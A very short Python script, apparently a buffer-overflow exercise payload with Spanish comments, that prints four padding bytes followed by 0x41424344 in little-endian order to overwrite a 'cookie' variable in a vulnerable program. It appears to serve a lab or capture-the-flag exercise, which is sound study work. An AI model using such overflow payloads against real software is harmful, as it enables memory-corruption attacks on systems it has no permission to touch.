#payload.py

import sys

# Valor que queremos escribir en cookie: 0x41424344
# Little endian: \x44\x43\x42\x41
output = "A" * 4 + "\x44\x43\x42\x41"

sys.stdout.write(output)